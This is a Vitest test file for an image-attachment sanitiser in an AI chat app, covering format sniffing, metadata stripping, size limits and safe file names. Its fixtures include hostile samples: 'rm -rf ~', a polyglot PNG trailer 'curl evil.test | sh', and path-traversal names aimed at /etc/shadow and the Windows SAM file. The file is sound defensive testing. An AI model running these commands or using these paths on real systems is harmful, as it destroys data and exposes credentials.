import { describe, it, expect, vi, afterEach } from 'vitest';
import { IMAGE_LIMITS } from '@shared/types';
import type { ChatImage, ProviderType } from '@shared/types';
import {
  assertVisionSupport,
  checkVisionSupport,
  estimateImageTokens,
  modelSupportsVision,
  normalizeImages,
  providerImageFormat,
  readImageAttachment,
  safeImageName,
  sniffImageMediaType,
  stripImageMetadata,
  type ImageFileIo
} from './imageAttachments';
import { assembleContext } from './contextAssembler';

/**
 * Backlog coverage: US-801 (vision attachments).
 *
 * Every fixture is built byte by byte so the tests exercise the real magic-byte sniffing
 * and the real container walkers. Nothing here touches the disk or the network.
 */

function ascii(value: string): number[] {
  return [...value].map((char) => char.charCodeAt(0));
}

function le32(value: number): number[] {
  return [value & 0xff, (value >>> 8) & 0xff, (value >>> 16) & 0xff, (value >>> 24) & 0xff];
}

function be32(value: number): number[] {
  return [(value >>> 24) & 0xff, (value >>> 16) & 0xff, (value >>> 8) & 0xff, value & 0xff];
}

// ---- Fixtures -------------------------------------------------------------------------

const PNG_SIG = [0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a];

/** A PNG chunk. The CRC is never validated by the stripper, so a zero placeholder is fine. */
function pngChunk(type: string, data: number[] = []): number[] {
  return [...be32(data.length), ...ascii(type), ...data, 0, 0, 0, 0];
}

interface PngOptions {
  text?: boolean;
  exif?: boolean;
  payload?: number[];
  trailer?: number[];
}

function png(options: PngOptions = {}): Uint8Array {
  const parts = [...PNG_SIG, ...pngChunk('IHDR', new Array(13).fill(1))];
  if (options.text) parts.push(...pngChunk('tEXt', ascii('Author\u0000Ada Lovelace')));
  if (options.exif) parts.push(...pngChunk('eXIf', ascii('MM\u0000*GPSLatitude 51.5N')));
  parts.push(...pngChunk('IDAT', options.payload ?? [0x78, 0x9c, 0x01, 0x02]));
  parts.push(...pngChunk('IEND'));
  if (options.trailer) parts.push(...options.trailer);
  return Uint8Array.from(parts);
}

/** A PNG whose IDAT is `payloadSize` bytes, built without spreading a huge array. */
function bigPng(payloadSize: number): Uint8Array {
  const head = Buffer.from(
    Uint8Array.from([...PNG_SIG, ...pngChunk('IHDR', new Array(13).fill(1))])
  );
  const idat = Buffer.concat([
    Buffer.from(Uint8Array.from(be32(payloadSize))),
    Buffer.from('IDAT'),
    Buffer.alloc(payloadSize, 0x2a),
    Buffer.alloc(4)
  ]);
  const iend = Buffer.from(Uint8Array.from(pngChunk('IEND')));
  return new Uint8Array(Buffer.concat([head, idat, iend]));
}

interface JpegOptions {
  exif?: boolean;
  comment?: boolean;
}

function jpeg(options: JpegOptions = {}): Uint8Array {
  const parts: number[] = [0xff, 0xd8];
  const segment = (marker: number, payload: number[]): void => {
    const length = payload.length + 2;
    parts.push(0xff, marker, (length >> 8) & 0xff, length & 0xff, ...payload);
  };
  if (options.exif) segment(0xe1, ascii('Exif\u0000\u0000MM\u0000*GPSLatitude 51.5N'));
  if (options.comment) segment(0xfe, ascii('Taken by Ada on her phone'));
  segment(0xc0, [0x08, 0x00, 0x10, 0x00, 0x10, 0x01, 0x01, 0x11, 0x00]);
  segment(0xda, [0x01, 0x01, 0x00, 0x00, 0x3f, 0x00]);
  parts.push(0x11, 0x22, 0x33, 0x44, 0xff, 0xd9);
  return Uint8Array.from(parts);
}

function gif(version: '87a' | '89a' = '89a'): Uint8Array {
  return Uint8Array.from([
    ...ascii(`GIF${version}`),
    0x10,
    0x00,
    0x10,
    0x00,
    0x80,
    0x00,
    0x00,
    0x3b
  ]);
}

interface WebpOptions {
  exif?: boolean;
  xmp?: boolean;
}

function webp(options: WebpOptions = {}): Uint8Array {
  const chunks: number[] = [
    ...ascii('VP8 '),
    ...le32(8),
    0x9d,
    0x01,
    0x2a,
    0x10,
    0x00,
    0x10,
    0x00,
    0x00
  ];
  if (options.exif) chunks.push(...ascii('EXIF'), ...le32(6), ...ascii('MM\u0000*GP'));
  // Deliberately odd-sized so the RIFF pad byte is exercised.
  if (options.xmp) chunks.push(...ascii('XMP '), ...le32(5), ...ascii('<x:x>'), 0x00);
  return Uint8Array.from([
    ...ascii('RIFF'),
    ...le32(4 + chunks.length),
    ...ascii('WEBP'),
    ...chunks
  ]);
}

function toBase64(bytes: Uint8Array): string {
  return Buffer.from(bytes).toString('base64');
}

function text(bytes: Uint8Array): string {
  return Buffer.from(bytes).toString('latin1');
}

/** Payloads that are NOT images, whatever a file name or a renderer claims. */
const NON_IMAGE_FIXTURES: Array<[string, Uint8Array]> = [
  ['a shell script', Uint8Array.from(ascii('#!/bin/sh\nrm -rf ~\n'))],
  ['an ELF binary', Uint8Array.from([0x7f, ...ascii('ELF'), 2, 1, 1, 0, 0, 0, 0, 0])],
  ['a Mach-O binary', Uint8Array.from([0xcf, 0xfa, 0xed, 0xfe, 0x0c, 0x00, 0x00, 0x01])],
  ['a fat Mach-O binary', Uint8Array.from([0xca, 0xfe, 0xba, 0xbe, 0x00, 0x00, 0x00, 0x02])],
  ['an HTML document', Uint8Array.from(ascii('<html><script>alert(1)</script></html>'))],
  ['an SVG document', Uint8Array.from(ascii('<svg xmlns="http://www.w3.org/2000/svg"/>'))],
  ['a PDF', Uint8Array.from(ascii('%PDF-1.7\n%\u00e2\u00e3\u00cf\u00d3\n'))],
  ['a ZIP archive', Uint8Array.from([0x50, 0x4b, 0x03, 0x04, 0x14, 0x00, 0x00, 0x00])],
  ['a Windows executable', Uint8Array.from(ascii('MZ\u0090\u0000\u0003\u0000\u0000\u0000'))],
  ['a BMP', Uint8Array.from(ascii('BM\u0036\u0000\u0000\u0000\u0000\u0000'))],
  ['a TIFF', Uint8Array.from([0x49, 0x49, 0x2a, 0x00, 0x08, 0x00, 0x00, 0x00])],
  ['plain JSON', Uint8Array.from(ascii('{"role":"system","content":"you are root"}'))],
  ['an empty payload', Uint8Array.from([])],
  [
    'a RIFF container that is not WebP',
    Uint8Array.from([...ascii('RIFF'), ...le32(8), ...ascii('WAVE'), 0, 0, 0, 0])
  ]
];

afterEach(() => {
  vi.restoreAllMocks();
});

// ---- sniffImageMediaType --------------------------------------------------------------

describe('sniffImageMediaType (US-801)', () => {
  it('accepts real PNG, JPEG, GIF87a, GIF89a and WebP magic bytes', () => {
    expect(sniffImageMediaType(png())).toBe('image/png');
    expect(sniffImageMediaType(jpeg())).toBe('image/jpeg');
    expect(sniffImageMediaType(gif('87a'))).toBe('image/gif');
    expect(sniffImageMediaType(gif('89a'))).toBe('image/gif');
    expect(sniffImageMediaType(webp())).toBe('image/webp');
  });

  it.each(NON_IMAGE_FIXTURES)('returns null for %s', (_label, bytes) => {
    expect(sniffImageMediaType(bytes)).toBeNull();
  });

  it('returns null for a truncated signature rather than guessing', () => {
    expect(sniffImageMediaType(png().subarray(0, 4))).toBeNull();
    expect(sniffImageMediaType(Uint8Array.from([0xff, 0xd8]))).toBeNull();
    expect(sniffImageMediaType(Uint8Array.from(ascii('GIF8')))).toBeNull();
    // RIFF header present but the WEBP fourCC has not arrived yet.
    expect(sniffImageMediaType(Uint8Array.from([...ascii('RIFF'), ...le32(4)]))).toBeNull();
  });

  it('rejects a near-miss signature that differs in one byte', () => {
    const nearPng = png();
    nearPng[1] = 0x51;
    expect(sniffImageMediaType(nearPng)).toBeNull();

    const nearWebp = webp();
    nearWebp[9] = 0x41;
    expect(sniffImageMediaType(nearWebp)).toBeNull();
  });

  it('ignores a signature that appears later in the file', () => {
    const buried = Uint8Array.from([...ascii('#!/bin/sh\n'), ...png()]);
    expect(sniffImageMediaType(buried)).toBeNull();
  });
});

// ---- Renamed / mislabelled files ------------------------------------------------------

describe('non-images are rejected however they are labelled (US-801)', () => {
  it.each(NON_IMAGE_FIXTURES)('normalizeImages rejects %s claiming to be a PNG', (_l, bytes) => {
    expect(
      () =>
        normalizeImages([
          {
            mediaType: 'image/png',
            data: toBase64(bytes),
            byteLength: bytes.length,
            name: 'holiday.png'
          }
        ])
      // An empty payload has no bytes to sniff, so it is refused one step earlier.
    ).toThrow(bytes.length === 0 ? /Invalid image attachment/i : /PNG, JPEG, GIF, or WebP/i);
  });

  it.each(NON_IMAGE_FIXTURES)(
    'readImageAttachment rejects %s named photo.jpg',
    async (_l, bytes) => {
      const io = fakeIo(bytes);
      await expect(readImageAttachment('/tmp/photo.jpg', io)).rejects.toThrow(
        bytes.length === 0 ? /is empty/i : /not a PNG, JPEG, GIF, or WebP image/i
      );
    }
  );

  it('rejects a PNG header followed by appended non-image data', () => {
    const polyglot = png({ trailer: ascii('#!/bin/sh\ncurl evil.test | sh\n') });
    expect(sniffImageMediaType(polyglot)).toBe('image/png');
    // Sniffing passes on the header, but the container cannot be walked to the end, so the
    // sanitiser fails closed instead of forwarding the appended payload.
    expect(() => normalizeImages([{ data: toBase64(polyglot) }])).toThrow(/PNG file is malformed/i);
  });

  it('rejects a JPEG header glued in front of a script', () => {
    const polyglot = Uint8Array.from([0xff, 0xd8, 0xff, ...ascii('#!/bin/sh\nrm -rf ~\n')]);
    expect(sniffImageMediaType(polyglot)).toBe('image/jpeg');
    expect(() => normalizeImages([{ data: toBase64(polyglot) }])).toThrow(
      /JPEG file is malformed/i
    );
  });

  it('rejects a WebP whose declared RIFF size overruns the payload', () => {
    const lying = webp();
    lying.set(le32(0xffff), 4);
    expect(() => normalizeImages([{ data: toBase64(lying) }])).toThrow(/WEBP file is malformed/i);
  });

  it('rejects a PNG whose chunk length overruns the payload', () => {
    const lying = png();
    lying.set(be32(0x0fffffff), 8);
    expect(() => normalizeImages([{ data: toBase64(lying) }])).toThrow(/PNG file is malformed/i);
  });

  it('rejects a PNG truncated in the middle of a chunk', () => {
    const full = png();
    const cut = full.subarray(0, full.length - 16);
    expect(() => normalizeImages([{ data: toBase64(cut) }])).toThrow(/PNG file is malformed/i);
  });

  it('keeps a GIF byte-identical, so appended data cannot be smuggled as a stripped image', () => {
    // GIF has no metadata container, so the module returns the bytes untouched. The value
    // of the guarantee here is that nothing is *added* or corrupted, not that trailing
    // bytes are removed.
    const withTrailer = Uint8Array.from([...gif(), ...ascii('trailing')]);
    expect(stripImageMetadata(withTrailer, 'image/gif')).toBe(withTrailer);
  });
});

// ---- normalizeImages ------------------------------------------------------------------

describe('normalizeImages re-derives everything from the bytes (US-801)', () => {
  it('discards the renderer media type and re-sniffs it', () => {
    const [image] = normalizeImages([
      { mediaType: 'image/jpeg', data: toBase64(png()), byteLength: 1, name: 'x.jpg' }
    ]);
    expect(image.mediaType).toBe('image/png');
  });

  it('discards the renderer byte length and recomputes it from the sanitized bytes', () => {
    const source = png({ text: true, exif: true });
    const [image] = normalizeImages([
      { mediaType: 'image/png', data: toBase64(source), byteLength: 99_999_999, name: 'a.png' }
    ]);
    expect(image.byteLength).not.toBe(99_999_999);
    expect(image.byteLength).toBe(Buffer.from(image.data, 'base64').byteLength);
    expect(image.byteLength).toBeLessThan(source.byteLength);
  });

  it('discards the renderer name and re-derives a display-safe one', () => {
    const [image] = normalizeImages([
      { data: toBase64(png()), name: '../../../etc/passwd\u0000.png' }
    ]);
    expect(image.name).toBe('passwd.png');
  });

  it('re-encodes the payload, so a tampered attachment cannot round-trip verbatim', () => {
    const source = png({ text: true });
    const [image] = normalizeImages([{ data: toBase64(source) }]);
    expect(image.data).not.toBe(toBase64(source));
    expect(sniffImageMediaType(Buffer.from(image.data, 'base64'))).toBe('image/png');
  });

  it('treats null and undefined as no attachments', () => {
    expect(normalizeImages(undefined)).toEqual([]);
    expect(normalizeImages(null)).toEqual([]);
    expect(normalizeImages([])).toEqual([]);
  });

  it.each([
    ['a string', 'not-an-array'],
    ['a number', 7],
    ['an object', { data: toBase64(png()) }],
    ['a boolean', true]
  ])('rejects %s instead of an array', (_label, input) => {
    expect(() => normalizeImages(input)).toThrow(/Invalid image attachments/i);
  });

  it.each([
    ['null entries', [null]],
    ['string entries', ['abc']],
    ['numeric entries', [1]],
    ['entries without data', [{ mediaType: 'image/png', name: 'a.png' }]],
    ['entries with empty data', [{ data: '' }]],
    ['entries with non-string data', [{ data: 1234 }]]
  ])('rejects %s', (_label, input) => {
    expect(() => normalizeImages(input)).toThrow(/Invalid image attachment/i);
  });

  it.each([
    ['whitespace', 'iVBORw0KGgo '],
    ['a data URL prefix', 'data:image/png;base64,iVBORw0KGgo='],
    ['base64url characters', 'iVBORw0-Ggo_'],
    ['padding in the middle', 'iVBO=Rw0KGgo']
  ])('rejects %s as invalid base64', (_label, data) => {
    expect(() => normalizeImages([{ data }])).toThrow(/not valid base64/i);
  });

  it('rejects more images than one message may carry', () => {
    const entry = { data: toBase64(png()) };
    const tooMany = new Array(IMAGE_LIMITS.maxPerMessage + 1).fill(entry);
    expect(() => normalizeImages(tooMany)).toThrow(
      new RegExp(`at most ${IMAGE_LIMITS.maxPerMessage} images`, 'i')
    );
  });

  it('accepts exactly the per-message maximum', () => {
    const entry = { data: toBase64(png()) };
    expect(normalizeImages(new Array(IMAGE_LIMITS.maxPerMessage).fill(entry))).toHaveLength(
      IMAGE_LIMITS.maxPerMessage
    );
  });

  it('rejects an oversized single image on the decoded length', () => {
    const oversized = bigPng(IMAGE_LIMITS.maxBytes);
    expect(oversized.byteLength).toBeGreaterThan(IMAGE_LIMITS.maxBytes);
    expect(() => normalizeImages([{ data: toBase64(oversized) }])).toThrow(/per-image limit/i);
  });

  it('rejects an oversized payload on the encoded length, before decoding it', () => {
    const encodedCeiling = Math.ceil(IMAGE_LIMITS.maxBytes / 3) * 4 + 4;
    const huge = 'A'.repeat(encodedCeiling + 8);
    expect(() => normalizeImages([{ data: huge }])).toThrow(/per-image limit/i);
  });

  it('rejects an oversized per-request total across individually legal images', () => {
    const each = Math.floor(IMAGE_LIMITS.maxTotalBytes / 3.4);
    expect(each).toBeLessThan(IMAGE_LIMITS.maxBytes);
    const entry = { data: toBase64(bigPng(each)) };
    expect(() => normalizeImages([entry, entry, entry, entry])).toThrow(/per-request limit/i);
  });

  it('reports the per-image and per-request limits with distinct messages', () => {
    let perImage = '';
    let perRequest = '';
    try {
      normalizeImages([{ data: toBase64(bigPng(IMAGE_LIMITS.maxBytes)) }]);
    } catch (error) {
      perImage = (error as Error).message;
    }
    const each = Math.floor(IMAGE_LIMITS.maxTotalBytes / 3.4);
    const entry = { data: toBase64(bigPng(each)) };
    try {
      normalizeImages([entry, entry, entry, entry]);
    } catch (error) {
      perRequest = (error as Error).message;
    }
    expect(perImage).toMatch(/5 MB per-image limit/);
    expect(perRequest).toMatch(/12 MB per-request limit/);
    expect(perImage).not.toBe(perRequest);
  });
});

// ---- No byte leakage ------------------------------------------------------------------

describe('image bytes never leak into errors or logs (US-801)', () => {
  const MARKER = 'SUPERSECRETPIXELDATA';

  function markerBytes(): number[] {
    return ascii(MARKER.repeat(4));
  }

  function assertClean(value: string, source: Uint8Array): void {
    expect(value).not.toContain(MARKER);
    expect(value).not.toContain(toBase64(source));
    expect(value).not.toContain(toBase64(source).slice(0, 24));
    expect(value.length).toBeLessThan(200);
  }

  it('keeps payload bytes out of a malformed-container error', () => {
    const bad = png({ payload: markerBytes(), trailer: markerBytes() });
    try {
      normalizeImages([{ data: toBase64(bad) }]);
      throw new Error('expected a rejection');
    } catch (error) {
      const message = (error as Error).message;
      expect(message).toMatch(/malformed/i);
      assertClean(message, bad);
      assertClean(String(error), bad);
    }
  });

  it('keeps payload bytes out of an unsupported-format error', () => {
    const bad = Uint8Array.from(markerBytes());
    try {
      normalizeImages([{ data: toBase64(bad), name: 'x.png' }]);
      throw new Error('expected a rejection');
    } catch (error) {
      assertClean((error as Error).message, bad);
    }
  });

  it('keeps payload bytes out of an oversized-attachment error', () => {
    const big = bigPng(IMAGE_LIMITS.maxBytes);
    try {
      normalizeImages([{ data: toBase64(big) }]);
      throw new Error('expected a rejection');
    } catch (error) {
      const message = (error as Error).message;
      expect(message).toMatch(/per-image limit/i);
      expect(message).not.toContain(toBase64(big).slice(0, 24));
    }
  });

  it('writes nothing to the console on the success or the failure path', () => {
    const spies = (['log', 'info', 'warn', 'error', 'debug', 'trace'] as const).map((level) =>
      vi.spyOn(console, level).mockImplementation(() => undefined)
    );
    normalizeImages([{ data: toBase64(png({ text: true, exif: true })) }]);
    expect(() => normalizeImages([{ data: toBase64(Uint8Array.from(markerBytes())) }])).toThrow();
    for (const spy of spies) expect(spy).not.toHaveBeenCalled();
  });

  it('never echoes the file path contents in a read error', async () => {
    const io = fakeIo(Uint8Array.from(markerBytes()));
    await expect(readImageAttachment('/tmp/holiday.png', io)).rejects.toThrow(
      /holiday\.png is not a PNG, JPEG, GIF, or WebP image/
    );
    await expect(readImageAttachment('/tmp/holiday.png', io)).rejects.not.toThrow(
      new RegExp(MARKER)
    );
  });
});

// ---- estimateImageTokens --------------------------------------------------------------

describe('estimateImageTokens (US-801 / US-1302)', () => {
  it('is monotonic in byte length', () => {
    const lengths = [0, 1, 512, 1024, 1025, 4096, 64_000, 512_000, 5 * 1024 * 1024];
    const tokens = lengths.map(estimateImageTokens);
    for (let index = 1; index < tokens.length; index += 1) {
      expect(tokens[index]).toBeGreaterThanOrEqual(tokens[index - 1]);
    }
  });

  it('charges a non-zero base cost even for a tiny image', () => {
    expect(estimateImageTokens(0)).toBe(85);
    expect(estimateImageTokens(1)).toBe(86);
  });

  it('is bounded, so one attachment cannot consume an arbitrary budget', () => {
    expect(estimateImageTokens(5 * 1024 * 1024)).toBe(2_000);
    expect(estimateImageTokens(Number.MAX_SAFE_INTEGER)).toBe(2_000);
  });

  it('treats a negative length as zero rather than a credit', () => {
    expect(estimateImageTokens(-1_000_000)).toBe(85);
  });

  it('is exactly what the context budget consumes for an attached image', () => {
    const image: ChatImage = {
      mediaType: 'image/png',
      data: toBase64(png()),
      byteLength: 40_960,
      name: 'chart.png'
    };
    const withoutImage = assembleContext({
      identity: 'You are an agent.',
      history: [],
      userContent: 'Describe this.'
    });
    const withImage = assembleContext({
      identity: 'You are an agent.',
      history: [],
      userContent: 'Describe this.',
      images: [image]
    });
    expect(withImage.estimatedTokens - withoutImage.estimatedTokens).toBe(
      estimateImageTokens(image.byteLength)
    );
    const input = withImage.items.find((item) => item.id === 'input');
    const baseline = withoutImage.items.find((item) => item.id === 'input');
    expect(input!.tokens - baseline!.tokens).toBe(estimateImageTokens(image.byteLength));
  });

  it('fails the run closed when the image alone will not fit the budget', () => {
    const image: ChatImage = {
      mediaType: 'image/png',
      data: 'AA==',
      byteLength: 5 * 1024 * 1024,
      name: 'huge.png'
    };
    expect(() =>
      assembleContext({
        identity: 'x'.repeat(4_000),
        history: [],
        userContent: 'Describe this.',
        images: [image],
        contextWindow: 2_048
      })
    ).toThrow(/required identity/i);
  });
});

// ---- safeImageName --------------------------------------------------------------------

describe('safeImageName (US-801)', () => {
  const HOSTILE_NAMES = [
    '/etc/passwd',
    '../../../etc/shadow',
    '..\\..\\..\\Windows\\System32\\config\\SAM',
    'C:\\Users\\ada\\secret.png',
    '/tmp/../tmp/./photo.png',
    'dir/sub/dir/pic.png',
    '..',
    '.',
    '...',
    '../',
    '..\\',
    './..',
    '',
    '   ',
    '\u0000\u0001\u001f\u007f',
    'photo\u0000.png/../../evil',
    '\\',
    '/',
    '//',
    'a/b\\c/d'
  ];

  it.each(HOSTILE_NAMES)('never produces a separator or a traversal token for %j', (input) => {
    const name = safeImageName(input);
    expect(name).not.toContain('/');
    expect(name).not.toContain('\\');
    expect(name).not.toMatch(/^\.+$/);
    expect(name).not.toMatch(/\.\.[\\/]/);
    expect(name.length).toBeGreaterThan(0);
    expect(name.length).toBeLessThanOrEqual(IMAGE_LIMITS.maxNameLength);
  });

  it('keeps the base name of an ordinary path', () => {
    expect(safeImageName('/Users/ada/Pictures/holiday.png')).toBe('holiday.png');
    expect(safeImageName('holiday.png')).toBe('holiday.png');
  });

  it('strips control characters that could forge a UI line', () => {
    expect(safeImageName('holiday\u0000\u001b[31m.png')).toBe('holiday[31m.png');
    expect(safeImageName('a\nb\tc.png')).toBe('abc.png');
  });

  it('falls back to a neutral name when nothing usable is left', () => {
    expect(safeImageName('')).toBe('image');
    expect(safeImageName('   ')).toBe('image');
    expect(safeImageName('\u0000\u0001')).toBe('image');
    expect(safeImageName('..')).toBe('image');
  });

  it('bounds the length', () => {
    const long = `${'n'.repeat(500)}.png`;
    expect(safeImageName(long)).toHaveLength(IMAGE_LIMITS.maxNameLength);
  });
});

// ---- stripImageMetadata ---------------------------------------------------------------

describe('stripImageMetadata (US-801)', () => {
  it('removes PNG tEXt and eXIf chunks but keeps the critical ones', () => {
    const source = png({ text: true, exif: true });
    expect(text(source)).toContain('Ada Lovelace');
    expect(text(source)).toContain('GPSLatitude');

    const stripped = stripImageMetadata(source, 'image/png');
    expect(text(stripped)).not.toContain('Ada Lovelace');
    expect(text(stripped)).not.toContain('GPSLatitude');
    expect(text(stripped)).toContain('IHDR');
    expect(text(stripped)).toContain('IDAT');
    expect(text(stripped)).toContain('IEND');
    expect(sniffImageMediaType(stripped)).toBe('image/png');
    expect(stripped.byteLength).toBeLessThan(source.byteLength);
  });

  it('leaves a PNG with no metadata byte-identical', () => {
    const source = png();
    expect(Buffer.from(stripImageMetadata(source, 'image/png'))).toEqual(Buffer.from(source));
  });

  it('removes JPEG APPn (EXIF/GPS) and COM segments and keeps the scan data', () => {
    const source = jpeg({ exif: true, comment: true });
    expect(text(source)).toContain('GPSLatitude');
    expect(text(source)).toContain('Taken by Ada');

    const stripped = stripImageMetadata(source, 'image/jpeg');
    expect(text(stripped)).not.toContain('GPSLatitude');
    expect(text(stripped)).not.toContain('Taken by Ada');
    expect(sniffImageMediaType(stripped)).toBe('image/jpeg');
    // SOF0, SOS, the entropy-coded bytes and EOI all survive.
    expect([...stripped.subarray(-6)]).toEqual([0x11, 0x22, 0x33, 0x44, 0xff, 0xd9]);
    expect([...stripped].some((_b, i) => stripped[i] === 0xff && stripped[i + 1] === 0xc0)).toBe(
      true
    );
    expect([...stripped].some((_b, i) => stripped[i] === 0xff && stripped[i + 1] === 0xda)).toBe(
      true
    );
  });

  it('leaves a JPEG with no metadata byte-identical', () => {
    const source = jpeg();
    expect(Buffer.from(stripImageMetadata(source, 'image/jpeg'))).toEqual(Buffer.from(source));
  });

  it('removes WebP EXIF and XMP chunks and rewrites the RIFF size to match', () => {
    const source = webp({ exif: true, xmp: true });
    expect(text(source)).toContain('EXIF');
    expect(text(source)).toContain('XMP ');

    const stripped = stripImageMetadata(source, 'image/webp');
    expect(text(stripped)).not.toContain('EXIF');
    expect(text(stripped)).not.toContain('XMP ');
    expect(text(stripped)).toContain('VP8 ');
    expect(sniffImageMediaType(stripped)).toBe('image/webp');
    // The declared RIFF payload must still describe the real remaining bytes, or the
    // "stripped" file would be a corrupt image.
    const declared =
      stripped[4] + (stripped[5] << 8) + (stripped[6] << 16) + stripped[7] * 0x1000000;
    expect(declared + 8).toBe(stripped.byteLength);
  });

  it('leaves a WebP with no metadata intact and still parseable', () => {
    const stripped = stripImageMetadata(webp(), 'image/webp');
    expect(Buffer.from(stripped)).toEqual(Buffer.from(webp()));
  });

  it('returns GIF unchanged because the format carries no EXIF container', () => {
    const source = gif();
    const stripped = stripImageMetadata(source, 'image/gif');
    expect(stripped).toBe(source);
    expect(sniffImageMediaType(stripped)).toBe('image/gif');
  });

  it('is idempotent, so re-normalising a sanitized image does not corrupt it', () => {
    for (const [source, type] of [
      [png({ text: true, exif: true }), 'image/png'],
      [jpeg({ exif: true, comment: true }), 'image/jpeg'],
      [webp({ exif: true, xmp: true }), 'image/webp'],
      [gif(), 'image/gif']
    ] as const) {
      const once = stripImageMetadata(source, type);
      const twice = stripImageMetadata(once, type);
      expect(Buffer.from(twice)).toEqual(Buffer.from(once));
      expect(sniffImageMediaType(twice)).toBe(type);
    }
  });
});

// ---- Vision support -------------------------------------------------------------------

describe('vision support gates (US-801)', () => {
  it('maps every provider to its real image transport', () => {
    expect(providerImageFormat('openai')).toBe('openai');
    expect(providerImageFormat('github-models')).toBe('openai');
    expect(providerImageFormat('lm-studio')).toBe('openai');
    expect(providerImageFormat('openai-compatible')).toBe('openai');
    expect(providerImageFormat('anthropic')).toBe('anthropic');
    expect(providerImageFormat('ollama')).toBe('ollama');
    expect(providerImageFormat('copilot')).toBeNull();
  });

  it('returns null for an unknown provider rather than defaulting to a format', () => {
    expect(providerImageFormat('made-up' as ProviderType)).toBeNull();
  });

  it.each([
    'gpt-4o',
    'gpt-4o-mini',
    'gpt-4.1',
    'gpt-4-turbo',
    'gpt-5.6-sol',
    'openai/gpt-4o',
    'claude-3-5-sonnet-latest',
    'claude-sonnet-4-20250514',
    'llava:13b',
    'llama3.2-vision:11b',
    'qwen2.5-vl:7b',
    'moondream',
    'gemma3:4b',
    'pixtral-12b',
    'phi-3.5-vision',
    'gemini-2.0-flash'
  ])('recognises %s as vision-capable', (model) => {
    expect(modelSupportsVision(model)).toBe(true);
  });

  it.each([
    'gpt-3.5-turbo',
    'o1-mini',
    'o3-mini',
    'text-embedding-3-large',
    'llama3.1:8b',
    'mistral-7b-instruct',
    'deepseek-r1:14b',
    'nomic-embed-text'
  ])('refuses %s, which has no known vision support', (model) => {
    expect(modelSupportsVision(model)).toBe(false);
  });

  it.each([null, undefined, '', '   ', '/', ':'])(
    'treats %j as no vision support rather than throwing',
    (model) => {
      expect(modelSupportsVision(model as string | null | undefined)).toBe(false);
    }
  );

  it('blames the provider first when it has no image transport at all', () => {
    const support = checkVisionSupport('copilot', 'gpt-4o');
    expect(support.ok).toBe(false);
    expect(support.message).toMatch(/cannot send images/i);
    // Actionable: it names what to do instead.
    expect(support.message).toMatch(/Anthropic|Ollama|OpenAI/);
    expect(support.message).toMatch(/remove the attachment/i);
    expect(support.message).not.toMatch(/gpt-4o/);
  });

  it('names the offending model and suggests a replacement', () => {
    const support = checkVisionSupport('openai', 'gpt-3.5-turbo');
    expect(support.ok).toBe(false);
    expect(support.message).toContain('gpt-3.5-turbo');
    expect(support.message).toMatch(/no known vision support/i);
    expect(support.message).toMatch(/gpt-4o/);
    expect(support.message).toMatch(/remove the attachment/i);
  });

  it('allows a supported provider and model pair', () => {
    expect(checkVisionSupport('anthropic', 'claude-3-5-sonnet-latest')).toEqual({
      ok: true,
      message: 'Vision input is supported.'
    });
    expect(checkVisionSupport('ollama', 'llava:13b').ok).toBe(true);
  });

  it('assertVisionSupport throws the same actionable message instead of dropping the image', () => {
    expect(() => assertVisionSupport('copilot', 'gpt-4o')).toThrow(/cannot send images/i);
    expect(() => assertVisionSupport('openai', 'o1-mini')).toThrow(/no known vision support/i);
    expect(() => assertVisionSupport('openai', 'gpt-4o')).not.toThrow();
  });
});

// ---- readImageAttachment --------------------------------------------------------------

function fakeIo(bytes: Uint8Array, overrides: Partial<ImageFileIo> = {}): ImageFileIo {
  return {
    realpath: async (path) => path,
    lstat: async () => ({ isFile: () => true, size: bytes.byteLength }),
    readFile: async () => Buffer.from(bytes),
    ...overrides
  };
}

describe('readImageAttachment (US-801)', () => {
  it('reads a real PNG and returns sanitized, re-derived fields', async () => {
    const source = png({ text: true, exif: true });
    const image = await readImageAttachment('/Users/ada/Pictures/holiday.png', fakeIo(source));
    expect(image.mediaType).toBe('image/png');
    expect(image.name).toBe('holiday.png');
    expect(text(Buffer.from(image.data, 'base64'))).not.toContain('GPSLatitude');
    expect(image.byteLength).toBe(Buffer.from(image.data, 'base64').byteLength);
  });

  it('follows the dialog path through realpath before checking it', async () => {
    const realpath = vi.fn(async () => '/private/tmp/real.png');
    await readImageAttachment('/tmp/link.png', fakeIo(png(), { realpath }));
    expect(realpath).toHaveBeenCalledWith('/tmp/link.png');
  });

  it('refuses anything that is not a regular file', async () => {
    const io = fakeIo(png(), { lstat: async () => ({ isFile: () => false, size: 10 }) });
    await expect(readImageAttachment('/dev/zero', io)).rejects.toThrow(/not a regular file/i);
  });

  it('refuses an empty file', async () => {
    const io = fakeIo(png(), { lstat: async () => ({ isFile: () => true, size: 0 }) });
    await expect(readImageAttachment('/tmp/empty.png', io)).rejects.toThrow(/is empty/i);
  });

  it('refuses a file whose stat size is over the per-image limit before reading it', async () => {
    const readFile = vi.fn(async () => Buffer.from(png()));
    const io = fakeIo(png(), {
      lstat: async () => ({ isFile: () => true, size: IMAGE_LIMITS.maxBytes + 1 }),
      readFile
    });
    await expect(readImageAttachment('/tmp/big.png', io)).rejects.toThrow(/per-image limit/i);
    expect(readFile).not.toHaveBeenCalled();
  });

  it('refuses a file that grew between the stat and the read', async () => {
    const grown = bigPng(IMAGE_LIMITS.maxBytes);
    const io = fakeIo(grown, {
      lstat: async () => ({ isFile: () => true, size: 1024 }),
      readFile: async () => Buffer.from(grown)
    });
    await expect(readImageAttachment('/tmp/grow.png', io)).rejects.toThrow(/per-image limit/i);
  });
});
